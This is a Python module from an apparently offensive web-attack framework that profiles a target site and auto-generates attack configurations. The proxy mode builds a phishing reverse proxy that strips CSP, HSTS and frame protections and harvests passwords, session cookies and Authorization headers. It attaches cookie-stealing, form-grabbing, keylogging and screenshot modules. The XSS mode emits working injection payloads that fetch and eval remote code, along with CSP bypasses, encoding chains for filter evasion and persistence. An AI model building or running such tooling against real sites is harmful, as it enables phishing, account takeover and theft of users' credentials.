"""
Auto-hooklet generator.

Takes a target URL, fetches the page, analyzes it (forms, CSP headers,
WAF detection, framework detection, loaded scripts), and generates a
hooklet YAML definition.
"""

from __future__ import annotations

import logging
import re
from typing import Any
from urllib.parse import urljoin, urlparse

import httpx

from .csp_analyzer import CSPAnalyzer
from .waf_detector import WAFDetector

logger = logging.getLogger("dominate.hooklet.auto_hooklet")

_LOGIN_FIELD_NAMES = {
    "password", "passwd", "pass", "pwd", "secret",
    "email", "e-mail", "mail",
    "user", "username", "login", "userid", "user_id",
    "account", "acct",
}

_FRAMEWORK_SIGNATURES: dict[str, list[re.Pattern[str]]] = {
    "jQuery": [
        re.compile(r"jquery[.-][\d.]+(?:\.min)?\.js", re.I),
        re.compile(r"jQuery\s*\(|jquery\.fn\.", re.I),
    ],
    "React": [
        re.compile(r"react(?:\.production|\.development)?(?:\.min)?\.js", re.I),
        re.compile(r"data-reactroot|_reactRootContainer|__NEXT_DATA__", re.I),
    ],
    "Angular": [
        re.compile(r"angular[.-][\d.]+(?:\.min)?\.js", re.I),
        re.compile(r"ng-app|ng-controller|ng-model|ng-bind", re.I),
        re.compile(r"angular\.module\(", re.I),
    ],
    "Vue": [
        re.compile(r"vue[.-][\d.]+(?:\.min)?\.js", re.I),
        re.compile(r"v-bind|v-model|v-if|v-for|data-v-[0-9a-f]", re.I),
        re.compile(r"__vue__|Vue\.component\(", re.I),
    ],
    "Bootstrap": [
        re.compile(r"bootstrap[.-][\d.]+(?:\.min)?\.(?:js|css)", re.I),
    ],
    "Svelte": [
        re.compile(r"svelte", re.I),
        re.compile(r"__svelte", re.I),
    ],
    "Next.js": [
        re.compile(r"/_next/static/", re.I),
        re.compile(r"__NEXT_DATA__", re.I),
    ],
    "Nuxt.js": [
        re.compile(r"/_nuxt/|__NUXT__", re.I),
    ],
}

_OAUTH_PATTERNS = [
    re.compile(r"accounts\.google\.com/o/oauth2", re.I),
    re.compile(r"login\.microsoftonline\.com", re.I),
    re.compile(r"github\.com/login/oauth", re.I),
    re.compile(r"facebook\.com/v\d+\.\d+/dialog/oauth", re.I),
    re.compile(r"appleid\.apple\.com/auth/", re.I),
    re.compile(r"oauth|openid|authorize\?.*client_id", re.I),
    re.compile(r"auth0\.com/authorize", re.I),
    re.compile(r"login\.salesforce\.com/services/oauth2", re.I),
    re.compile(r"api\.twitter\.com/oauth", re.I),
]


async def analyze_target(url: str, timeout: float = 15.0) -> dict[str, Any]:
    """Fetch and analyze a target URL for hooklet generation.

    Returns a structured analysis covering login forms, CSP, WAF,
    frameworks, OAuth redirects, and loaded scripts.
    """
    analysis: dict[str, Any] = {
        "url": url,
        "domain": urlparse(url).hostname or "",
        "login_forms": [],
        "csp": None,
        "waf": [],
        "frameworks": [],
        "oauth_redirects": [],
        "scripts": [],
        "meta": {},
    }

    try:
        async with httpx.AsyncClient(
            timeout=timeout,
            follow_redirects=True,
            verify=False,
        ) as client:
            resp = await client.get(url, headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            })

            body = resp.text
            headers = resp.headers
            analysis["meta"]["status_code"] = resp.status_code
            analysis["meta"]["content_type"] = headers.get("content-type", "")
            analysis["meta"]["server"] = headers.get("server", "")

            analysis["login_forms"] = _detect_login_forms(body)
            analysis["csp"] = _analyze_csp(headers)
            analysis["frameworks"] = _detect_frameworks(body)
            analysis["oauth_redirects"] = _detect_oauth(body)
            analysis["scripts"] = _extract_scripts(body, url)

    except httpx.HTTPError as e:
        logger.error("HTTP error fetching %s: %s", url, e)
        analysis["meta"]["error"] = str(e)
        return analysis
    except Exception as e:
        logger.error("Error analyzing %s: %s", url, e)
        analysis["meta"]["error"] = str(e)
        return analysis

    try:
        detector = WAFDetector(timeout=timeout)
        waf_results = await detector.detect(url)
        analysis["waf"] = detector.to_dict(waf_results)
    except Exception as e:
        logger.warning("WAF detection failed for %s: %s", url, e)
        analysis["waf"] = []

    return analysis


def _detect_login_forms(html_body: str) -> list[dict[str, Any]]:
    forms: list[dict[str, Any]] = []

    form_pattern = re.compile(
        r"<form\b([^>]*)>(.*?)</form>", re.I | re.S
    )

    for match in form_pattern.finditer(html_body):
        attrs_str = match.group(1)
        form_body = match.group(2)

        inputs = re.findall(
            r"<input\b([^>]*)>", form_body, re.I
        )

        form_fields = []
        has_login_field = False

        for input_attrs in inputs:
            field_name = _extract_attr(input_attrs, "name") or ""
            field_type = _extract_attr(input_attrs, "type") or "text"
            field_id = _extract_attr(input_attrs, "id") or ""

            is_login = (
                field_name.lower() in _LOGIN_FIELD_NAMES
                or field_type.lower() in ("password", "email")
                or any(kw in field_id.lower() for kw in _LOGIN_FIELD_NAMES)
            )

            if is_login:
                has_login_field = True

            form_fields.append({
                "name": field_name,
                "type": field_type,
                "id": field_id,
                "is_credential": is_login,
            })

        if has_login_field:
            action = _extract_attr(attrs_str, "action") or ""
            method = _extract_attr(attrs_str, "method") or "GET"
            forms.append({
                "action": action,
                "method": method.upper(),
                "fields": form_fields,
            })

    return forms


def _extract_attr(attrs_str: str, name: str) -> str | None:
    pattern = re.compile(
        rf"""{name}\s*=\s*(?:"([^"]*)"|'([^']*)'|(\S+))""", re.I
    )
    m = pattern.search(attrs_str)
    if not m:
        return None
    return m.group(1) or m.group(2) or m.group(3)


def _analyze_csp(headers: httpx.Headers) -> dict[str, Any] | None:
    csp_header = headers.get("content-security-policy")
    if not csp_header:
        csp_header = headers.get("content-security-policy-report-only")
        if not csp_header:
            return None

    analyzer = CSPAnalyzer()
    report = analyzer.parse(csp_header)
    return analyzer.to_dict(report)


def _detect_frameworks(html_body: str) -> list[str]:
    detected = []
    for name, patterns in _FRAMEWORK_SIGNATURES.items():
        for pat in patterns:
            if pat.search(html_body):
                detected.append(name)
                break
    return detected


def _detect_oauth(html_body: str) -> list[str]:
    found = []
    for pat in _OAUTH_PATTERNS:
        matches = pat.findall(html_body)
        for m in matches:
            if m not in found:
                found.append(m)
    return found


def _extract_scripts(html_body: str, base_url: str) -> list[dict[str, str]]:
    scripts: list[dict[str, str]] = []
    seen: set[str] = set()

    for m in re.finditer(r'<script\b([^>]*)(?:>(.*?)</script>|/>)', html_body, re.I | re.S):
        attrs = m.group(1)
        src = _extract_attr(attrs, "src")
        if src:
            abs_src = urljoin(base_url, src)
            if abs_src not in seen:
                seen.add(abs_src)
                scripts.append({"type": "external", "src": abs_src})
        else:
            inline_code = (m.group(2) or "").strip()
            if inline_code:
                preview = inline_code[:200]
                scripts.append({"type": "inline", "preview": preview})

    return scripts


async def generate_hooklet(
    target_url: str,
    hooklet_type: str = "proxy",
    hook_url: str = "{hook_url}",
    timeout: float = 15.0,
) -> dict[str, Any]:
    """Analyze a target and generate a hooklet YAML definition.

    Args:
        target_url: The URL to analyze.
        hooklet_type: Either "proxy" or "xss".
        hook_url: The hook URL placeholder for payloads.
        timeout: HTTP request timeout in seconds.

    Returns:
        A hooklet YAML-ready dict matching the project's hooklet schema.
    """
    analysis = await analyze_target(target_url, timeout=timeout)
    domain = analysis["domain"]

    if hooklet_type == "proxy":
        return _build_proxy_hooklet(analysis, domain, hook_url)
    return _build_xss_hooklet(analysis, domain, hook_url)


def _build_proxy_hooklet(
    analysis: dict[str, Any], domain: str, hook_url: str
) -> dict[str, Any]:
    capture_creds: list[dict[str, str]] = []
    for form in analysis.get("login_forms", []):
        for field in form.get("fields", []):
            if field.get("is_credential") and field.get("name"):
                label = field["name"]
                if field["type"] == "password":
                    label = "password"
                elif field["type"] == "email" or "email" in field["name"].lower():
                    label = "email"
                elif any(kw in field["name"].lower() for kw in ("user", "login", "acct")):
                    label = "username"
                capture_creds.append({
                    "selector": f"input[name='{field['name']}']",
                    "label": label,
                })

    if not capture_creds:
        capture_creds = [
            {"selector": "input[type='password']", "label": "password"},
            {"selector": "input[type='email']", "label": "email"},
            {"selector": "input[name='username']", "label": "username"},
        ]

    strip_headers = ["content-security-policy", "x-frame-options", "strict-transport-security"]
    if analysis.get("csp"):
        strip_headers.append("content-security-policy-report-only")

    auto_modules = ["recon/fingerprint", "creds/cookie_steal", "creds/form_grabber"]
    if analysis.get("login_forms"):
        auto_modules.append("creds/keylogger")

    hooklet: dict[str, Any] = {
        "name": f"Auto - {domain}",
        "description": f"Auto-generated proxy hooklet for {domain}",
        "type": "proxy",
        "version": "1.0",
        "auto_generated": True,
        "target": {
            "domains": [domain],
            "url": analysis["url"],
        },
        "proxy": {
            "phishing_domain": "{operator_domain}",
            "ssl": "auto",
            "strip_headers": strip_headers,
            "inject_point": "before_body_close",
        },
        "capture": {
            "credentials": capture_creds,
            "tokens": [
                {"cookie": "session*"},
                {"cookie": "auth*"},
                {"cookie": "token*"},
                {"header": "Authorization"},
            ],
        },
        "hook": {
            "auto_modules": auto_modules,
            "delayed_modules": [
                {"delay": 60, "module": "spy/screenshot"},
            ],
        },
        "analysis": {
            "frameworks": analysis.get("frameworks", []),
            "oauth_detected": bool(analysis.get("oauth_redirects")),
            "waf_detected": any(
                w.get("detected") for w in analysis.get("waf", [])
            ),
            "csp_strength": (
                analysis["csp"]["overall_strength"]
                if analysis.get("csp")
                else "none"
            ),
            "login_forms_found": len(analysis.get("login_forms", [])),
        },
    }

    waf_list = [w for w in analysis.get("waf", []) if w.get("detected")]
    if waf_list:
        hooklet["analysis"]["waf_names"] = [w["waf_name"] for w in waf_list]

    if analysis.get("csp") and analysis["csp"].get("bypasses"):
        hooklet["analysis"]["csp_bypasses"] = len(analysis["csp"]["bypasses"])

    return hooklet


def _build_xss_hooklet(
    analysis: dict[str, Any], domain: str, hook_url: str
) -> dict[str, Any]:
    variants: list[dict[str, Any]] = [
        {
            "name": "script_tag",
            "code": f"<script src=\"{hook_url}\"></script>",
            "context": ["html_body"],
            "stealth": "low",
        },
        {
            "name": "img_onerror",
            "code": f"<img src=x onerror=\"fetch('{hook_url}').then(r=>r.text()).then(eval)\">",
            "context": ["html_body", "html_attribute"],
            "stealth": "medium",
        },
        {
            "name": "svg_onload",
            "code": f"<svg onload=\"import('{hook_url}')\">",
            "context": ["html_body"],
            "stealth": "medium",
        },
        {
            "name": "details_ontoggle",
            "code": f"<details open ontoggle=\"fetch('{hook_url}').then(r=>r.text()).then(eval)\"><summary style=\"display:none\"></summary></details>",
            "context": ["html_body"],
            "stealth": "high",
        },
    ]

    csp = analysis.get("csp")
    if csp and csp.get("bypasses"):
        for bypass in csp["bypasses"]:
            if bypass.get("payload_hint"):
                variants.append({
                    "name": f"csp_bypass_{bypass['technique']}",
                    "code": bypass["payload_hint"].replace("{hook_url}", hook_url),
                    "context": ["html_body"],
                    "stealth": "medium",
                    "note": bypass["description"],
                })

    encoding_chains: list[list[str]] = [
        ["plain"],
        ["html_entities"],
        ["unicode_escape"],
        ["base64", "atob_eval"],
        ["url"],
        ["double_url_encode"],
    ]

    auto_modules = ["recon/fingerprint", "creds/cookie_steal", "creds/keylogger"]

    hooklet: dict[str, Any] = {
        "name": f"Auto XSS - {domain}",
        "description": f"Auto-generated XSS hooklet for {domain}",
        "type": "xss_reflected",
        "version": "1.0",
        "auto_generated": True,
        "target": {
            "domains": [domain],
            "url": analysis["url"],
        },
        "payload": {
            "variants": variants,
            "encoding_chains": encoding_chains,
            "context_payloads": {
                "inside_attribute": f"x\" onfocus=fetch(\"{hook_url}\").then(r=>r.text()).then(eval) autofocus=\"",
                "inside_script": f"';fetch('{hook_url}').then(r=>r.text()).then(eval);//",
                "inside_href": f"javascript:fetch('{hook_url}').then(r=>r.text()).then(eval)",
            },
        },
        "hook": {
            "auto_modules": auto_modules,
            "delayed_modules": [
                {"delay": 60, "module": "recon/dom_dump"},
                {"delay": 120, "module": "spy/screenshot"},
            ],
            "persistence": True,
            "evasion": True,
        },
        "analysis": {
            "frameworks": analysis.get("frameworks", []),
            "waf_detected": any(
                w.get("detected") for w in analysis.get("waf", [])
            ),
            "csp_strength": (
                csp["overall_strength"] if csp else "none"
            ),
        },
    }

    waf_list = [w for w in analysis.get("waf", []) if w.get("detected")]
    if waf_list:
        hooklet["analysis"]["waf_names"] = [w["waf_name"] for w in waf_list]
        hooklet["analysis"]["waf_evasion_needed"] = True

    return hooklet
